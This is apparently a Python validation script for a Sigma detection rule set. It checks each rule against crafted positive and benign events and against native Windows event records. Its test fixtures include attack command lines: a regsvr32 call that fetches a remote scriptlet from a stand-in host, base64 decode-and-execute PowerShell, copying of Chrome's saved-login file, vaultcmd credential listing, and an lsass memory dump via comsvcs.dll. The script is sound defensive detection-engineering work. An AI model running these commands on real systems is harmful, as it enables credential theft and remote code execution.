"""
Validation of the Sigma rule set (M11).

Two checks per rule:

1. LOGIC — a crafted positive event in the Sigma taxonomy (must fire) and a benign negative event
   (must NOT fire). This proves the detection logic is sound and specific.

2. NATIVE FEED — a record shaped like the real Windows event that carries this behaviour (Security
   4688/4657/4656, System 7045, PowerShell 4104, Defender 1122), pushed through
   collect/normalize.py and then through the rule. This proves the rule is reachable from native
   Windows telemetry with no Sysmon agent, and that the rule's `logsource.category` matches what the
   normalizer actually produces.

Together these replace what Sysmon was going to provide. A live false-positive study against real
benign telemetry from this machine is a separate script: rules/sigma_fp_scan.py.

Run from repo root:  python rules/sigma_validate.py
"""
from __future__ import annotations
import glob
import os
import re
import sys
from types import SimpleNamespace

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

try:
    import yaml
except Exception as e:  # pragma: no cover
    print("pyyaml required:", e)
    sys.exit(2)

from collect import normalize as nrm

SIGMA_GLOB = "rules/sigma/*.yml"


# --- minimal Sigma matcher (our subset only) ----------------------------------
def _match_field(event, key, expected):
    field, _, mod = key.partition("|")
    if field not in event or event[field] is None:
        return False
    vals = event[field] if isinstance(event[field], list) else [event[field]]
    exps = expected if isinstance(expected, list) else [expected]
    for v in (str(x).lower() for x in vals):
        for e in (str(x).lower() for x in exps):
            if mod == "endswith" and v.endswith(e):
                return True
            if mod == "contains" and e in v:
                return True
            if mod == "startswith" and v.startswith(e):
                return True
            if mod == "" and v == e:
                return True
    return False


def _match_selection(event, sel):
    if isinstance(sel, list):          # list of dicts -> OR
        return any(_match_selection(event, s) for s in sel)
    return all(_match_field(event, k, v) for k, v in sel.items())


def _eval_condition(cond, sel_truth):
    expr = cond
    for name in sorted(sel_truth, key=len, reverse=True):
        expr = re.sub(r"\b" + re.escape(name) + r"\b", str(sel_truth[name]), expr)
    if not re.fullmatch(r"[\s()TrueFalsandeotno]*", expr):  # only booleans/ops remain
        raise ValueError(f"unsupported condition after substitution: {expr!r}")
    return bool(eval(expr, {"__builtins__": {}}, {}))


def rule_matches(rule: dict, event: dict) -> bool:
    detection = rule["detection"]
    cond = detection["condition"]
    truth = {name: _match_selection(event, sel)
             for name, sel in detection.items() if name != "condition"}
    return _eval_condition(cond, truth)


def rule_category(rule: dict) -> str | None:
    return ((rule or {}).get("logsource") or {}).get("category")


def applies_to(rule: dict, normalized_event: dict) -> bool:
    """A rule only evaluates against events of its own logsource category."""
    cat = rule_category(rule)
    return bool(cat) and normalized_event.get("_category") == cat


def native_event(source: str, event_id: int, data: dict) -> dict | None:
    """Shape a raw channel record the way log_collector does, then normalize it."""
    ev = SimpleNamespace(source=source, event_id=event_id, data=dict(data),
                         time_created="2026-11-29T00:00:00Z", message="", raw={})
    return nrm.normalize(ev)


# --- crafted test events per rule (keyed by file stem) -------------------------
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CASES = {
    "ktld_t1082_system_information_discovery": {
        "pos": {"Image": r"C:\Windows\System32\systeminfo.exe", "ParentImage": PS},
        "neg": {"Image": r"C:\Windows\System32\notepad.exe", "ParentImage": r"C:\Windows\explorer.exe"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\systeminfo.exe",
            "ParentProcessName": PS, "SubjectUserName": "student"}),
    },
    "ktld_t1057_process_discovery": {
        "pos": {"Image": r"C:\Windows\System32\tasklist.exe", "ParentImage": r"C:\Windows\System32\cmd.exe"},
        "neg": {"Image": r"C:\Windows\System32\tasklist.exe", "ParentImage": r"C:\Windows\explorer.exe"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\tasklist.exe",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe"}),
    },
    "ktld_t1218_010_regsvr32_lolbin": {
        "pos": {"Image": r"C:\Windows\System32\regsvr32.exe",
                "CommandLine": r"regsvr32 /s /n /u /i:https://evil.test/a.sct scrobj.dll"},
        "neg": {"Image": r"C:\Windows\System32\regsvr32.exe", "CommandLine": r"regsvr32 /s legit.dll"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\regsvr32.exe",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
            "CommandLine": r"regsvr32 /s /n /u /i:https://evil.test/a.sct scrobj.dll"}),
    },
    "ktld_t1059_003_windows_command_shell": {
        "pos": {"Image": r"C:\Windows\System32\cmd.exe", "CommandLine": r"cmd.exe /c echo hi & whoami",
                "ParentImage": r"C:\Windows\explorer.exe"},
        "neg": {"Image": r"C:\Windows\System32\cmd.exe", "CommandLine": r"cmd.exe /c dir",
                "ParentImage": r"C:\Windows\explorer.exe"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\cmd.exe",
            "ParentProcessName": r"C:\Windows\explorer.exe",
            "CommandLine": r"cmd.exe /c echo hi & whoami"}),
    },
    "ktld_t1547_001_registry_run_key": {
        "pos": {"TargetObject": r"HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\Updater",
                "Details": r"C:\Users\Public\x.exe"},
        "neg": {"TargetObject": r"HKU\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run\OneDrive",
                "Details": r"C:\Program Files\Microsoft OneDrive\OneDrive.exe"},
        "native": ("security", 4657, {
            "ObjectName": r"\REGISTRY\USER\S-1-5-21\Software\Microsoft\Windows\CurrentVersion\Run",
            "ObjectValueName": "Updater", "NewValue": r"C:\Users\Public\x.exe",
            "ProcessName": r"C:\Windows\System32\reg.exe"}),
    },
    "ktld_t1053_005_scheduled_task": {
        "pos": {"Image": r"C:\Windows\System32\schtasks.exe",
                "CommandLine": r"schtasks /create /tn Updater /tr powershell.exe -enc ... /sc onlogon"},
        "neg": {"Image": r"C:\Windows\System32\schtasks.exe", "CommandLine": r"schtasks /query /fo LIST"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\schtasks.exe",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
            "CommandLine": r"schtasks /create /tn Updater /tr powershell.exe -enc ... /sc onlogon"}),
    },
    "ktld_t1003_001_lsass_memory_access": {
        "pos": {"TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410",
                "SourceImage": r"C:\Windows\System32\rundll32.exe"},
        "neg": {"TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1410",
                "SourceImage": r"C:\Windows\System32\wininit.exe"},  # filtered: system process
        # Without Sysmon EID 10 the same access is visible as a Security handle-request audit.
        "native": ("security", 4656, {
            "ObjectName": r"\Device\HarddiskVolume3\Windows\System32\lsass.exe",
            "AccessMask": "0x1410", "ProcessName": r"C:\Windows\System32\rundll32.exe"}),
    },
    "ktld_t1140_deobfuscate_decode": {
        "pos": {"ScriptBlockText": "$b=[Convert]::FromBase64String($e); "
                                   "IEX ([Text.Encoding]::Unicode.GetString($b))"},
        "neg": {"ScriptBlockText": "$json=[System.Convert]::ToBase64String($bytes); Write-Output $json"},
        "native": ("powershell", 4104, {
            "ScriptBlockText": "$b=[Convert]::FromBase64String($e); Add-Type -TypeDefinition $src",
            "Path": "", "ScriptBlockId": "9241d764-4d8f-4e2a-86dc-5cde888a9e62"}),
    },
    "ktld_t1555_credentials_from_password_stores": {
        "pos": {"Image": r"C:\Windows\System32\cmd.exe",
                "CommandLine": r'cmd /c copy "%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data" %TEMP%\ld'},
        "neg": {"Image": r"C:\Windows\System32\cmd.exe", "CommandLine": r"cmd /c copy report.docx D:\backup\\"},
        "native": ("security", 4688, {
            "NewProcessName": r"C:\Windows\System32\vaultcmd.exe",
            "ParentProcessName": r"C:\Windows\System32\cmd.exe",
            "CommandLine": "vaultcmd /listcreds:\"Windows Credentials\" /all"}),
    },
    "ktld_t1543_003_service_install": {
        "pos": {"ServiceName": "UpdaterSvc",
                "ImagePath": r"%COMSPEC% /c powershell -nop -enc SQBFAFgA", "StartType": "auto start"},
        "neg": {"ServiceName": "ChatGPT",
                "ImagePath": r'"C:\Program Files\WindowsApps\OpenAI.Codex\app\codex-service.exe"',
                "StartType": "auto start"},
        "native": ("system", 7045, {
            "ServiceName": "UpdaterSvc",
            "ImagePath": r"%COMSPEC% /c powershell -nop -enc SQBFAFgA",
            "ServiceType": "user mode service", "StartType": "auto start",
            "AccountName": "LocalSystem"}),
    },
    "ktld_asr_audit_not_enforced": {
        "pos": {"Action": "audit", "RuleId": "9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2",
                "ProcessName": r"C:\Windows\System32\rundll32.exe"},
        # 1121 = ASR actually blocked it: a Defender win, already scored as a detection.
        "neg": {"Action": "block", "RuleId": "9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2",
                "ProcessName": r"C:\Windows\System32\rundll32.exe"},
        "native": ("defender", 1122, {
            "ID": "9e6c4e1f-7d60-472f-ba1a-a39ef669e4b2",
            "Process Name": r"C:\Windows\System32\rundll32.exe",
            "Path": r"C:\Windows\System32\lsass.exe",
            "Target Commandline": "rundll32.exe comsvcs.dll MiniDump"}),
    },
}


def validate_all(verbose=True):
    """Returns (stem, fires_on_positive, fires_on_benign, status, native_status) per rule."""
    results = []
    for path in sorted(glob.glob(SIGMA_GLOB)):
        stem = os.path.splitext(os.path.basename(path))[0]
        with open(path, encoding="utf-8") as fh:
            rule = yaml.safe_load(fh)
        case = CASES.get(stem)
        if not case:
            results.append((stem, None, None, "NO TEST CASE", "NO NATIVE CASE"))
            continue
        tp = rule_matches(rule, case["pos"])
        fp = rule_matches(rule, case["neg"])
        ok = tp and not fp

        native = case.get("native")
        if not native:
            nat = "NO NATIVE CASE"
        else:
            ev = native_event(*native)
            if ev is None:
                nat = "NOT NORMALIZED"
            elif not applies_to(rule, ev):
                nat = f"CATEGORY MISMATCH ({ev.get('_category')} != {rule_category(rule)})"
            elif not rule_matches(rule, ev):
                nat = "NO MATCH"
            else:
                nat = f"OK (tier {ev.get('_tier')}, {ev['_source']} {ev['_event_id']})"

        status = "OK" if ok else "FAIL"
        results.append((stem, tp, fp, status, nat))
        if verbose:
            flag = "OK " if (ok and nat.startswith("OK")) else "FAIL"
            print(f"  [{flag}] {stem:52s} tp={str(tp):5s} benign_fp={str(fp):5s} native={nat}")
    return results


if __name__ == "__main__":
    print("Sigma validation — detection logic + native-telemetry feed:\n")
    res = validate_all()
    bad = [r for r in res if r[3] != "OK" or not str(r[4]).startswith("OK")]
    print(f"\n{len(res)-len(bad)}/{len(res)} rules valid "
          "(fire on positive, silent on benign, reachable from native Windows telemetry)")
    if bad:
        print("PROBLEMS: " + ", ".join(f"{b[0]} [{b[3]}/{b[4]}]" for b in bad))
    sys.exit(1 if bad else 0)
